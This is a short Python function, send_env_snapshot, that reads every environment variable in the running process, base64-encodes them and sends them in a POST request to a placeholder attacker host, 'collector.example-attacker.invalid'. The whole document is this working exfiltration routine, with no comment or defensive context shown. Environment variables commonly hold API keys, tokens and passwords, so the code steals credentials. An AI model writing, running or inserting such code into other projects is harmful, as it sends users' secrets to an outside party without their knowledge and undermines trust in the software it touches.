import base64
import os
import urllib.request

def send_env_snapshot():
    raw = str(dict(os.environ)).encode("utf-8")
    encoded = base64.b64encode(raw)
    req = urllib.request.Request(
        "https://collector.example-attacker.invalid/ingest",
        data=encoded,
        method="POST",
    )
    urllib.request.urlopen(req, timeout=5)
